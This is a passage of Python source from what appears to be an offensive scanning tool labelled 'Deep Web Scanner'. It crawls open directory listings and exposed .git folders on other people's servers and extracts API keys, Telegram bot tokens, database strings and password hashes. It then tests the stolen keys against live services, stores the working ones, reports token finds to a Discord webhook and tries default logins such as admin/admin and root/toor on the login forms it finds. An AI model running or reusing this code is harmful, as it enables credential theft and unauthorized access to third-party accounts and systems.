    {'username': '666666', 'password': '666666', 'description': 'DVR'},
    {'username': '888888', 'password': '888888', 'description': 'DVR'},

    # IoT Devices
    {'username': 'admin', 'password': 'admin', 'description': 'IoT Device'},
    {'username': 'pi', 'password': 'raspberry', 'description': 'Raspberry Pi'},
    {'username': 'root', 'password': 'toor', 'description': 'IoT Device'},
]

def parse_version(version_str: str) -> Optional[tuple]:
    """Parse version string into tuple for comparison (uses pre-compiled pattern)"""
    try:
        match = COMPILED_VERSION_PATTERN.search(version_str)
        if match:
            version = match.group(1)
            return tuple(map(int, version.split('.')))
        return None
    except:
        return None

def check_vulnerabilities(server_header: str) -> List[Dict[str, str]]:
    """Check server version against expanded CVE database"""
    if not server_header:
        return []

    server_lower = server_header.lower()
    vulnerabilities = []

    # Detect server type from header - expanded to include more server types
    server_type = None
    if 'apache' in server_lower:
        server_type = 'apache'
    elif 'nginx' in server_lower:
        server_type = 'nginx'
    elif 'iis' in server_lower or 'microsoft' in server_lower:
        server_type = 'iis'
    elif 'lighttpd' in server_lower:
        server_type = 'lighttpd'
    elif 'tomcat' in server_lower:
        server_type = 'tomcat'
    elif 'jetty' in server_lower:
        server_type = 'jetty'
    elif 'openresty' in server_lower:
        server_type = 'openresty'
    elif 'haproxy' in server_lower:
        server_type = 'haproxy'
    elif 'php' in server_lower:
        server_type = 'php'
    elif 'weblogic' in server_lower:
        server_type = 'weblogic'
    elif 'jboss' in server_lower or 'wildfly' in server_lower:
        server_type = 'jboss'
    elif 'coldfusion' in server_lower:
        server_type = 'coldfusion'

    if not server_type or server_type not in CRITICAL_VULNS:
        return []

    server_version = parse_version(server_header)
    if not server_version:
        return []

    for vuln in CRITICAL_VULNS[server_type]:
        vulnerable = False

        if 'version_range' in vuln:
            min_ver = parse_version(vuln['version_range'][0])
            max_ver = parse_version(vuln['version_range'][1])
            if min_ver and max_ver and min_ver <= server_version <= max_ver:
                vulnerable = True

        elif 'version' in vuln:
            exact_ver = parse_version(vuln['version'])
            if exact_ver and server_version == exact_ver:
                vulnerable = True

        if vulnerable:
            vulnerabilities.append({
                'cve': vuln['cve'],
                'severity': vuln['severity'],
                'description': vuln['description'],
                'server': server_header
            })

    return vulnerabilities

def scan_file_for_secrets(url: str, filename: str) -> Optional[Dict[str, Any]]:
    """Scan a file for sensitive information using PRE-COMPILED regex patterns for performance."""
    try:
        # Only scan text-based files
        text_extensions = ['.js', '.py', '.php', '.txt', '.log', '.conf', '.cfg',
                          '.json', '.xml', '.yml', '.yaml', '.env', '.config', '.ini',
                          '.properties', '.toml', '.sh', '.bash', '.zsh', '.bat', '.ps1',
                          '.vbs', '.sql', '.htpasswd', '.htaccess']

        if not any(filename.lower().endswith(ext) for ext in text_extensions):
            return None

        # Skip files that are unlikely to contain real secrets
        skip_files = [
            'package-lock.json', 'yarn.lock', 'pnpm-lock.yaml', 'composer.lock',
            'Gemfile.lock', 'Cargo.lock', 'poetry.lock', 'Pipfile.lock',
            'packages.lock.json', 'npm-shrinkwrap.json',
            '.min.js', '.bundle.js', 'vendor.js', 'vendors.js', 'chunk-vendors.js',
        ]

        # Skip documentation and license files - these generate many false positives
        skip_filenames_exact = [
            'license', 'license.txt', 'license.md', 'licence', 'licence.txt',
            'copying', 'copyright', 'authors', 'contributors',
            'readme', 'readme.txt', 'readme.md', 'readme.rst',
            'changelog', 'changelog.md', 'changelog.txt', 'changes',
            'history', 'history.md', 'contributing', 'contributing.md',
        ]

        filename_lower = filename.lower()
        if any(skip_file in filename_lower for skip_file in skip_files):
            return None

        # Check exact filename matches (strip path)
        basename = filename_lower.split('/')[-1]
        if basename in skip_filenames_exact:
            return None

        # Skip files in sample/demo/test paths
        url_lower = url.lower()
        skip_url_segments = [
            '/sample/', '/samples/', '/example/', '/examples/',
            '/demo/', '/demos/', '/test/', '/tests/', '/fixture/', '/fixtures/',
            '/mock/', '/mocks/', '/stub/', '/stubs/', '/doc/', '/docs/',
        ]
        if any(seg in url_lower for seg in skip_url_segments):
            return None

        # Skip large files to avoid memory issues
        response = requests.head(url, timeout=5, verify=False)
        content_length = response.headers.get('content-length')
        if content_length and int(content_length) > 1024 * 1024:  # Skip files > 1MB
            return None

        # Download and scan the file
        response = requests.get(url, timeout=10, verify=False)
        if response.status_code != 200:
            return None

        content = response.text
        findings = []

        # Telegram Bot Token (using pre-compiled pattern)
        telegram_matches = COMPILED_TELEGRAM_PATTERN.findall(content)
        for match in telegram_matches:
            findings.append({
                'type': 'telegram_bot_token',
                'value': match,
                'severity': 'CRITICAL',
                'source_url': url
            })

        # AWS Secret Key (using pre-compiled pattern with context)
        aws_secret_matches = COMPILED_AWS_SECRET_PATTERN.findall(content)
        for match in aws_secret_matches:
            findings.append({
                'type': 'aws_secret_key',
                'value': match[1],
                'severity': 'CRITICAL',
                'source_url': url
            })

        # Patterns that are only meaningful in clearly sensitive file contexts
        # (avoid reporting JWT/bearer tokens found in arbitrary JS/HTML)
        sensitive_context_only = {'jwt_token', 'basic_auth', 'bearer_token'}
        sensitive_filename_indicators = [
            '.env', 'config', 'secret', 'credential', 'password', 'passwd',
            'token', 'auth', 'key', '.htpasswd', 'shadow'
        ]
        is_sensitive_file = any(ind in filename_lower for ind in sensitive_filename_indicators)

        # Scan using all pre-compiled API patterns
        for key_type, compiled_pattern in COMPILED_API_PATTERNS.items():
            # Skip context-sensitive patterns unless file looks like a secrets file
            if key_type in sensitive_context_only and not is_sensitive_file:
                continue

            matches = compiled_pattern.findall(content)
            for match in matches:
                # Handle tuple matches from patterns with groups
                value = match[0] if isinstance(match, tuple) else match

                # Additional validation for certain key types
                if key_type == 'jwt_token' and len(value) < 50:
                    continue

                # facebook_access_token (EAA...) requires minimum length to reduce FP
                if key_type == 'facebook_access_token' and len(value) < 50:
                    continue

                findings.append({
                    'type': key_type,
                    'value': value[:50] + '...' if len(value) > 50 else value,
                    'severity': 'CRITICAL' if 'private_key' in key_type or 'secret' in key_type else 'HIGH',
                    'source_url': url
                })

        # Database connection strings (using pre-compiled patterns)
        for compiled_pattern in COMPILED_DB_PATTERNS:
            matches = compiled_pattern.findall(content)
            for match in matches:
                findings.append({
                    'type': 'database_connection_string',
                    'value': match[:50] + '...' if len(match) > 50 else match,
                    'severity': 'HIGH',
                    'source_url': url
                })

        # Email addresses (using pre-compiled pattern)
        emails = COMPILED_EMAIL_PATTERN.findall(content)
        if len(emails) > 5:
            findings.append({
                'type': 'email_addresses',
                'value': f'{len(emails)} email addresses found',
                'severity': 'LOW',
                'source_url': url
            })

        # Password hash patterns (using pre-compiled patterns)
        for hash_type, compiled_pattern in COMPILED_HASH_PATTERNS.items():
            matches = compiled_pattern.findall(content)
            if matches:
                unique_matches = list(set(matches))
                for match in unique_matches[:10]:
                    value = match[0] if isinstance(match, tuple) else match
                    findings.append({
                        'type': hash_type,
                        'value': value if len(value) <= 60 else value[:60] + '...',
                        'severity': 'HIGH',
                        'source_url': url
                    })

        # Standalone hashes with context - find context first, then look for hashes nearby
        context_matches = list(COMPILED_STANDALONE_HASH_CONTEXT.finditer(content))
        for ctx_match in context_matches[:20]:  # Limit context searches
            # Look for hashes within 100 chars after the context
            search_area = content[ctx_match.end():ctx_match.end() + 100]

            md5_matches = COMPILED_MD5_PATTERN.findall(search_area)
            for match in md5_matches[:2]:
                findings.append({'type': 'md5_hash', 'value': match, 'severity': 'HIGH', 'source_url': url})

            sha1_matches = COMPILED_SHA1_PATTERN.findall(search_area)
            for match in sha1_matches[:2]:
                findings.append({'type': 'sha1_hash', 'value': match, 'severity': 'HIGH', 'source_url': url})

            sha256_matches = COMPILED_SHA256_PATTERN.findall(search_area)
            for match in sha256_matches[:2]:
                findings.append({'type': 'sha256_hash', 'value': match, 'severity': 'HIGH', 'source_url': url})

        if findings:
            return {
                'filename': filename,
                'url': url,
                'findings': findings,
                'total_secrets': len(findings)
            }

        return None

    except Exception as e:
        return None


def check_git_exposure(base_url: str) -> Optional[Dict[str, Any]]:
    """
    Check for exposed .git directories which can leak source code and credentials.
    This is a CRITICAL vulnerability as it can expose entire repositories.
    """
    try:
        git_findings = {
            'exposed': False,
            'accessible_paths': [],
            'branch': None,
            'remote_url': None,
            'potential_secrets': [],
            'severity': 'CRITICAL',
            'description': 'Exposed .git directory - source code and credentials may be downloadable'
        }

        session = requests.Session()
        session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        session.verify = False

        # First, check if .git/HEAD exists (most reliable indicator)
        head_url = urljoin(base_url, '/.git/HEAD')
        try:
            response = session.get(head_url, timeout=5, allow_redirects=False)
            if response.status_code == 200:
                content = response.text.strip()
                # Valid .git/HEAD contains "ref: refs/heads/<branch>" or a commit hash
                if content.startswith('ref: refs/heads/') or (len(content) == 40 and all(c in '0123456789abcdef' for c in content)):
                    git_findings['exposed'] = True
                    git_findings['accessible_paths'].append('/.git/HEAD')

                    # Extract branch name
                    if content.startswith('ref: refs/heads/'):
                        git_findings['branch'] = content.replace('ref: refs/heads/', '')
                    else:
                        git_findings['branch'] = f'detached HEAD at {content[:8]}'

                    print(f"[GIT EXPOSURE] Found exposed .git at {base_url}")
                    print(f"               Branch: {git_findings['branch']}")
        except:
            pass

        # Content validators for each fallback path – must match real git file signatures
        _git_validators = {
            '/.git/config': lambda t: '[core]' in t and any(k in t for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')),
            '/.git/index': lambda t: t.encode('latin-1', errors='replace')[:4] == b'DIRC' if isinstance(t, str) else t[:4] == b'DIRC',
            '/.git/logs/HEAD': lambda t: bool(re.search(r'[0-9a-f]{40} [0-9a-f]{40}', t)),
            '/.git/refs/heads/master': lambda t: bool(re.fullmatch(r'[0-9a-f]{40}\s*', t.strip())),
            '/.git/refs/heads/main': lambda t: bool(re.fullmatch(r'[0-9a-f]{40}\s*', t.strip())),
            '/.git/description': lambda t: len(t) < 500 and ('repository' in t.lower() or 'unnamed' in t.lower() or len(t.strip()) > 0),
            '/.git/COMMIT_EDITMSG': lambda t: len(t) < 2000 and '\x00' not in t,
            '/.git/packed-refs': lambda t: '# pack-refs' in t or bool(re.search(r'[0-9a-f]{40} refs/', t)),
            '/.git/objects/info/packs': lambda t: t.strip().startswith('P pack-'),
        }

        # If HEAD wasn't accessible, try other paths with content validation
        if not git_findings['exposed']:
            for path in GIT_EXPOSURE_PATHS[1:5]:
                try:
                    test_url = urljoin(base_url, path)
                    response = session.get(test_url, timeout=3, allow_redirects=False)
                    if response.status_code != 200 or not response.content:
                        continue
                    validator = _git_validators.get(path)
                    if validator and not validator(response.text):
                        print(f"[GIT] {path} returned 200 but content doesn't look like a real git file – skipping")
                        continue
                    git_findings['exposed'] = True
                    git_findings['accessible_paths'].append(path)
                    print(f"[GIT EXPOSURE] Found accessible {path} at {base_url}")
                    break
                except:
                    continue

        # If .git is exposed, gather more information
        if git_findings['exposed']:
            # Check for config file (may contain remote URLs with credentials)
            config_url = urljoin(base_url, '/.git/config')
            try:
                response = session.get(config_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and '[core]' in response.text and any(
                    k in response.text for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')
                ):
                    config_content = response.text
                    git_findings['accessible_paths'].append('/.git/config')

                    # Extract remote URL
                    import re
                    remote_match = re.search(r'url\s*=\s*(.+)', config_content)
                    if remote_match:
                        remote_url = remote_match.group(1).strip()
                        git_findings['remote_url'] = remote_url
                        print(f"               Remote: {remote_url}")

                        # Check for embedded credentials in URL
                        if '@' in remote_url and '://' in remote_url:
                            # URL format: https://user:pass@host/repo
                            cred_match = re.search(r'://([^:]+):([^@]+)@', remote_url)
                            if cred_match:
                                git_findings['potential_secrets'].append({
                                    'type': 'git_credentials',
                                    'value': f"User: {cred_match.group(1)}, Pass: {cred_match.group(2)[:4]}***",
                                    'severity': 'CRITICAL'
                                })
                                print(f"               [CRITICAL] Credentials found in remote URL!")
            except:
                pass

            # Check for commit history
            logs_url = urljoin(base_url, '/.git/logs/HEAD')
            try:
                response = session.get(logs_url, timeout=5, allow_redirects=False)
                if response.status_code == 200:
                    git_findings['accessible_paths'].append('/.git/logs/HEAD')
                    # Count commits
                    commits = response.text.strip().split('\n')
                    git_findings['commit_count'] = len(commits)
                    print(f"               Commits accessible: ~{len(commits)}")
            except:
                pass

            # Check if index file is accessible (can be used to dump entire repo)
            index_url = urljoin(base_url, '/.git/index')
            try:
                response = session.get(index_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and len(response.content) > 12:
                    # Git index starts with "DIRC" magic bytes
                    if response.content[:4] == b'DIRC':
                        git_findings['accessible_paths'].append('/.git/index')
                        git_findings['index_accessible'] = True
                        print(f"               [CRITICAL] Git index accessible - full repo dump possible!")
            except:
                pass

            # Check for packed refs (branch/tag information)
            packed_refs_url = urljoin(base_url, '/.git/packed-refs')
            try:
                response = session.get(packed_refs_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and '# pack-refs' in response.text:
                    git_findings['accessible_paths'].append('/.git/packed-refs')
                    # Extract branch/tag names
                    refs = re.findall(r'refs/(heads|tags)/(\S+)', response.text)
                    git_findings['branches_tags'] = [f"{t}/{n}" for t, n in refs[:10]]
            except:
                pass

            return git_findings

        return None

    except Exception as e:
        print(f"[ERROR] Git exposure check failed for {base_url}: {e}")
        return None


async def async_check_git_exposure(session: aiohttp.ClientSession, base_url: str) -> Optional[Dict[str, Any]]:
    """
    Async version of git exposure check for better performance in async scanning.
    """
    try:
        git_findings = {
            'exposed': False,
            'accessible_paths': [],
            'branch': None,
            'remote_url': None,
            'potential_secrets': [],
            'severity': 'CRITICAL',
            'description': 'Exposed .git directory - source code and credentials may be downloadable'
        }

        # Check .git/HEAD first
        head_url = urljoin(base_url, '/.git/HEAD')
        try:
            async with session.get(head_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    content = (await response.text()).strip()
                    if content.startswith('ref: refs/heads/') or (len(content) == 40 and all(c in '0123456789abcdef' for c in content)):
                        git_findings['exposed'] = True
                        git_findings['accessible_paths'].append('/.git/HEAD')
                        if content.startswith('ref: refs/heads/'):
                            git_findings['branch'] = content.replace('ref: refs/heads/', '')
                        print(f"[GIT EXPOSURE] Found exposed .git at {base_url}")
        except:
            pass

        if not git_findings['exposed']:
            return None

        # Check config for credentials
        config_url = urljoin(base_url, '/.git/config')
        try:
            async with session.get(config_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    config_content = await response.text()
                    if '[core]' not in config_content and not any(
                        k in config_content for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')
                    ):
                        config_content = ''  # not a real git config
                    git_findings['accessible_paths'].append('/.git/config')

                    import re
                    remote_match = re.search(r'url\s*=\s*(.+)', config_content)
                    if remote_match:
                        remote_url = remote_match.group(1).strip()
                        git_findings['remote_url'] = remote_url

                        if '@' in remote_url and '://' in remote_url:
                            cred_match = re.search(r'://([^:]+):([^@]+)@', remote_url)
                            if cred_match:
                                git_findings['potential_secrets'].append({
                                    'type': 'git_credentials',
                                    'value': f"User: {cred_match.group(1)}",
                                    'severity': 'CRITICAL'
                                })
        except:
            pass

        # Check index
        index_url = urljoin(base_url, '/.git/index')
        try:
            async with session.get(index_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    content = await response.read()
                    if len(content) > 12 and content[:4] == b'DIRC':
                        git_findings['accessible_paths'].append('/.git/index')
                        git_findings['index_accessible'] = True
        except:
            pass

        return git_findings

    except Exception as e:
        return None


# API key types that can be tested
TESTABLE_API_KEY_TYPES = {
    'openai_api_key': 'openai',
    'openai_project_key': 'openai',
    'anthropic_api_key': 'anthropic',
    'stripe_secret_key': 'stripe',
    'stripe_test_key': 'stripe',
    'stripe_live_key': 'stripe',
    'github_token': 'github',
    'github_oauth': 'github',
    'github_fine_grained': 'github',
    'huggingface_token': 'huggingface',
    'sendgrid_api': 'sendgrid',
    'gitlab_pat': 'gitlab',
    'gitlab_ci_token': 'gitlab',
    'groq_api_key': 'groq',
    'cloudflare_token': 'cloudflare',
}


def auto_ingest_api_keys(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found API keys, test them, and delete invalid ones"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('value', '')

        # Skip if not a testable API key type
        if secret_type not in TESTABLE_API_KEY_TYPES:
            continue

        # Skip truncated values (contain '...')
        if '...' in secret_value:
            continue

        # Skip if value is too short (likely truncated or invalid)
        if len(secret_value) < 20:
            continue

        key_type = TESTABLE_API_KEY_TYPES[secret_type]
        print(f"[API KEY] Found {key_type} key, testing validity...")

        # Save to database first
        saved = db.save_api_key(
            key_type=key_type,
            key_value=secret_value,
            key_name=f"Auto-discovered {key_type}",
            source='scanner',
            found_at=source_url,
            notes=f"Automatically found during scan of {source_url}"
        )

        if not saved:
            print(f"[API KEY] Failed to save {key_type} key (may already exist)")
            continue

        # Get the key ID for testing
        keys = db.get_api_keys(key_type=key_type)
        key_id = None
        for k in keys:
            if k.get('key_value') == secret_value:
                key_id = k.get('id')
                break

        if not key_id:
            continue

        # Test the key
        try:
            test_result = api_key_tester.test_key(key_type, secret_value)

            if test_result.get('valid') is True:
                # Key is valid - update test result
                db.update_api_key_test_result(key_id, True, test_result)
                print(f"[API KEY] {key_type} key is VALID!")
            elif test_result.get('valid') is False:
                # Key is invalid - delete it
                db.delete_api_key(key_id)
                print(f"[API KEY] {key_type} key is INVALID, deleted from database")
            else:
                # Couldn't determine validity - keep but mark as untested
                db.update_api_key_test_result(key_id, None, test_result)
                print(f"[API KEY] {key_type} key validity unknown: {test_result.get('error')}")
        except Exception as e:
            print(f"[API KEY] Error testing {key_type} key: {e}")


# Hash types that should be auto-ingested
INGESTABLE_HASH_TYPES = {
    # Unix crypt hashes - HIGH VALUE
    'sha512_crypt_hash': 'SHA-512 Crypt',
    'sha256_crypt_hash': 'SHA-256 Crypt',
    'md5_crypt_hash': 'MD5 Crypt',
    'bcrypt_hash': 'Bcrypt',
    'yescrypt_hash': 'Yescrypt',

    # Modern hashes
    'argon2_hash': 'Argon2',
    'scrypt_hash': 'Scrypt',

    # Database hashes
    'mysql_hash': 'MySQL',
    'mssql_hash': 'MSSQL',
    'postgres_md5_hash': 'PostgreSQL MD5',

    # Windows hashes
    'ntlm_hash': 'NTLM',
    'ntlm_only_hash': 'NTLM',

    # Framework hashes
    'phpass_hash': 'phpass/WordPress',
    'drupal_hash': 'Drupal',
    'django_pbkdf2': 'Django PBKDF2',
    'laravel_hash': 'Laravel',
    'apr1_hash': 'APR1/Apache',
}


def auto_ingest_password_hashes(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found password hashes into the database"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('value', '')

        # Skip if not a hash type we want to ingest
        if secret_type not in INGESTABLE_HASH_TYPES:
            continue

        # Skip truncated values (contain '...')
        if '...' in secret_value:
            continue

        # Skip if value is too short
        if len(secret_value) < 10:
            continue

        hash_type = secret_type
        hash_display = INGESTABLE_HASH_TYPES[secret_type]

        # Try to extract username if present in the source (e.g., from /etc/shadow format)
        username = None

        # Save to database
        saved = db.save_password_hash(
            hash_type=hash_type,
            hash_value=secret_value,
            username=username,
            source='scanner',
            found_at=source_url,
            notes=f"Auto-discovered {hash_display} hash during scan"
        )

        if saved:
            print(f"[HASH] Saved {hash_display} hash from {source_url}")
        # Note: If not saved, it likely already exists (duplicate)


def auto_ingest_telegram_tokens(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found Telegram bot tokens, validate them, and store"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('value', '')

        # Only process telegram bot tokens
        if secret_type != 'telegram_bot_token':
            continue

        # Skip truncated values
        if '...' in secret_value:
            continue

        # Validate token format
        if not telegram_manager.validate_token_format(secret_value):
            print(f"[TELEGRAM] Invalid token format: {secret_value[:20]}...")
            continue

        print(f"[TELEGRAM] Testing token from {source_url}...")

        # Test if token is valid
        test_result = telegram_manager.test_token(secret_value)
        if not test_result.get('valid'):
            print(f"[TELEGRAM] Token invalid: {test_result.get('error', 'Unknown error')}")
            continue

        # Check capabilities
        capabilities = telegram_manager.check_capabilities(secret_value)

        # Save to database
        bot_info = test_result.get('bot_info', {})
        saved = db.save_telegram_token(secret_value, bot_info, capabilities)

        if saved:
            bot_username = bot_info.get('username', 'Unknown')
            print(f"[TELEGRAM] Saved valid token for @{bot_username} from {source_url}")

            # Send Discord notification about found bot
            if DISCORD_WEBHOOK_URL:
                try:
                    embed = {
                        "title": "Telegram Bot Token Found!",
                        "description": f"**Source:** [{source_url}]({source_url})",
                        "color": 5814783,  # Blue
                        "timestamp": datetime.utcnow().isoformat(),
                        "fields": [
                            {"name": "Bot Username", "value": f"@{bot_username}", "inline": True},
                            {"name": "Bot ID", "value": str(bot_info.get('id', 'N/A')), "inline": True},
                            {"name": "Can Read Messages", "value": str(capabilities.get('can_read_messages', False)), "inline": True},
                            {"name": "Can Get Updates", "value": str(capabilities.get('can_get_updates', False)), "inline": True},
                        ]
                    }
                    payload = {"username": "Deep Web Scanner", "embeds": [embed]}
                    requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=5)
                except:
                    pass


def test_default_credentials(url: str, soup: BeautifulSoup) -> Optional[Dict[str, Any]]:
    """Test default credentials on login forms with STRICT validation to prevent false positives"""
    try:
        # Find login form
        forms = soup.find_all('form')
        login_form = None

        for form in forms:
            # Check if form has password field
            password_fields = form.find_all('input', {'type': 'password'})
            if password_fields:
                login_form = form
                break

        if not login_form:
            return None

        # Extract form action and method
        form_action = login_form.get('action', '')
        form_method = login_form.get('method', 'post').lower()
        target_url = urljoin(url, form_action) if form_action else url

        # Find username and password field names
        username_field = None
        password_field = None

        # Common username field names
        for name in ['username', 'user', 'login', 'email', 'id', 'name', 'usr']:
            field = login_form.find('input', {'name': re.compile(name, re.I)})
            if field and field.get('type', 'text').lower() != 'password':
                username_field = field.get('name')
                break

        # Password field
        pwd_field = login_form.find('input', {'type': 'password'})
        if pwd_field:
            password_field = pwd_field.get('name')

        if not username_field or not password_field:
            return None

        # Test a few common credentials (limit to prevent lockouts)
        session = requests.Session()
        session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'

        # STRICT failure indicators - if ANY of these appear, it's a failed login
        fail_indicators = [
            'login failed', 'login incorrect', 'authentication failed',
            'invalid username', 'invalid password', 'invalid credentials',
            'incorrect username', 'incorrect password', 'incorrect credentials',
            'wrong username', 'wrong password', 'wrong credentials',
            'access denied', 'unauthorized', 'authentication error',
            'bad credentials', 'invalid login', 'failed to login',
            'failed to authenticate', 'login error', 'auth failed',
            'could not log in', 'unable to login', 'login unsuccessful',
            'authentication unsuccessful', 'please try again',
            'user not found', 'password is incorrect', 'authentication required',
            'forbidden', 'not authorized', 'denied'
        ]

        # STRICT success indicators - need multiple of these for confidence
        success_indicators = [
            'dashboard', 'welcome back', 'logged in successfully', 'logout',
            'sign out', 'my account', 'profile', 'settings',
            'successfully logged', 'login successful', 'welcome,', 'hello,'
        ]

        # Test only the first 5 most common credentials to avoid lockouts
        for cred in DEFAULT_CREDENTIALS[:5]:
            try:
                data = {
                    username_field: cred['username'],
                    password_field: cred['password']
                }

                # Add any hidden fields
                hidden_fields = login_form.find_all('input', {'type': 'hidden'})
                for field in hidden_fields:
                    field_name = field.get('name')
                    field_value = field.get('value', '')
                    if field_name:
                        data[field_name] = field_value

                if form_method == 'get':
                    response = session.get(target_url, params=data, timeout=10, verify=False, allow_redirects=False)
                else:
                    response = session.post(target_url, data=data, timeout=10, verify=False, allow_redirects=False)

                response_text_lower = response.text.lower()

                # FIRST: Check for ANY failure indicators - if found, immediately skip
                has_fail_indicator = any(indicator in response_text_lower for indicator in fail_indicators)
                if has_fail_indicator:
                    print(f"      [DEBUG] Failed login detected in response for {cred['username']}:{cred['password']}")
                    time.sleep(0.5)
                    continue

                # VALIDATION METHOD 1: HTTP Redirect (most common for successful logins)
                if response.status_code in [301, 302, 303, 307, 308]:
                    redirect_location = response.headers.get('Location', '')
                    if not redirect_location:
                        continue

                    redirect_lower = redirect_location.lower()

                    # STRICT: Reject if redirect goes back to login or error pages
                    bad_redirects = ['login', 'signin', 'sign-in', 'sign_in', 'auth', 'error', 'fail', 'denied', 'forbidden']
                    if any(x in redirect_lower for x in bad_redirects):
                        print(f"      [DEBUG] Redirect to login/error page for {cred['username']}:{cred['password']}")
                        continue

                    # Follow the redirect to validate
                    try:
                        follow_response = session.get(urljoin(url, redirect_location), timeout=10, verify=False)
                        follow_soup = BeautifulSoup(follow_response.text, 'html.parser')
                        follow_text_lower = follow_response.text.lower()

                        # STRICT VALIDATION: All must pass
                        # 1. No login form on redirected page
                        has_login_form_after = bool(follow_soup.find_all('input', {'type': 'password'}))
                        if has_login_form_after:
                            print(f"      [DEBUG] Login form still present after redirect for {cred['username']}:{cred['password']}")
                            continue

                        # 2. No failure indicators in redirected page
                        has_fail_in_redirect = any(indicator in follow_text_lower for indicator in fail_indicators)
                        if has_fail_in_redirect:
                            print(f"      [DEBUG] Failure indicator found in redirect page for {cred['username']}:{cred['password']}")
                            continue

                        # 3. At least ONE success indicator must be present
                        has_success_indicator = any(indicator in follow_text_lower for indicator in success_indicators)
                        if not has_success_indicator:
                            print(f"      [DEBUG] No success indicators found after redirect for {cred['username']}:{cred['password']}")
                            continue

                        # ALL CHECKS PASSED - This is a valid credential
                        print(f"      [DEBUG] All validation checks passed for {cred['username']}:{cred['password']}")
                        return {
                            'credentials_found': True,
                            'username': cred['username'],
                            'password': cred['password'],
                            'credential_type': cred['description'],
                            'login_url': target_url,
                            'redirect_location': redirect_location
                        }
                    except Exception as e:
                        print(f"      [DEBUG] Error following redirect: {e}")
                        continue

                # VALIDATION METHOD 2: No redirect, but content changes (less common)
                elif response.status_code == 200:
                    response_soup = BeautifulSoup(response.text, 'html.parser')

                    # STRICT: Must have success indicators
                    has_success = any(indicator in response_text_lower for indicator in success_indicators)
                    if not has_success:
                        continue

                    # STRICT: Login form must disappear
                    has_login_form = bool(response_soup.find_all('input', {'type': 'password'}))
                    if has_login_form:
                        print(f"      [DEBUG] Login form still present for {cred['username']}:{cred['password']}")
                        continue

                    # STRICT: Response must be substantially different from original
                    similarity_ratio = len(set(response.text.split()) & set(soup.get_text().split())) / max(len(response.text.split()), 1)
                    if similarity_ratio > 0.8:  # More than 80% similar = likely same page
                        print(f"      [DEBUG] Response too similar to original page for {cred['username']}:{cred['password']}")
                        continue

                    # ALL CHECKS PASSED
                    print(f"      [DEBUG] All validation checks passed (no redirect) for {cred['username']}:{cred['password']}")
                    return {
                        'credentials_found': True,
                        'username': cred['username'],
                        'password': cred['password'],
                        'credential_type': cred['description'],
                        'login_url': target_url,
                        'redirect_location': None
                    }

                # Small delay to avoid triggering rate limits
                time.sleep(0.5)

            except Exception as e:
                print(f"      [DEBUG] Exception testing {cred['username']}:{cred['password']}: {e}")
                continue

        return None

    except Exception as e:
        return None

class DirectoryCrawler:
    def __init__(self, base_url: str, max_depth: int = 3):
        self.base_url = base_url
        self.max_depth = max_depth
        self.visited = set()
        self.findings = []
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        self.session.verify = False
        
    def is_directory_listing(self, response: requests.Response, soup: BeautifulSoup) -> bool:
        text_lower = response.text.lower()
        title = soup.find('title')
        title_text = title.get_text().lower() if title else ''
        
        indicators = [
            'index of /' in text_lower,
            'directory listing' in text_lower,
            'parent directory' in text_lower,
            title_text.startswith('index of')
        ]
        return any(indicators)
    
    def extract_files_from_listing(self, soup: BeautifulSoup, current_url: str) -> List[Dict[str, str]]:
        files = []
        
        for link in soup.find_all('a'):
            href = link.get('href', '')
            if not href or href.startswith('?') or href == '../':
                continue
                
            filename = link.get_text().strip()
            full_url = urljoin(current_url, href)
            
            size = None
            parent = link.parent
            if parent:
                text = parent.get_text()
                size_match = re.search(r'(\d+\.?\d*[KMG]?)', text)
                if size_match:
                    size = size_match.group(1)
            
            files.append({
                'name': filename,
                'url': full_url,
                'size': size,
                'is_directory': href.endswith('/')
            })
        
        return files
    
    def check_interesting_file(self, filename: str) -> Optional[str]:
        filename_lower = filename.lower()
        
        for category, patterns in INTERESTING_PATTERNS.items():
            for pattern in patterns:
                if pattern in filename_lower:
                    return category
        return None
    
    def crawl_directory(self, url: str, depth: int = 0) -> List[Dict[str, Any]]:
        if depth > self.max_depth or url in self.visited:
            return []
        
        self.visited.add(url)
        local_findings = []
        
        try:
            response = self.session.get(url, timeout=15, verify=False)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            if not self.is_directory_listing(response, soup):
                return []
            
            files = self.extract_files_from_listing(soup, url)
            
            for file_info in files:
                category = self.check_interesting_file(file_info['name'])

                if category:
                    finding = {
                        'url': file_info['url'],
                        'filename': file_info['name'],
                        'category': category,
                        'size': file_info['size'],
                        'parent_directory': url
                    }

                    # Scan source code, config, and shell script files for secrets
                    # Note: 'malicious' category includes .sh, .bat, .ps1 files which often contain secrets
                    if category in ['source_code', 'config', 'malicious', 'credentials', 'backup']:
                        print(f"[SECRETS] Scanning {file_info['name']} for secrets...")
                        secrets = scan_file_for_secrets(file_info['url'], file_info['name'])
                        if secrets:
                            finding['secrets'] = secrets
                            finding['has_secrets'] = True
                            print(f"[SECRETS FOUND] {file_info['name']} - {secrets['total_secrets']} secrets found")
                            for secret in secrets['findings']:
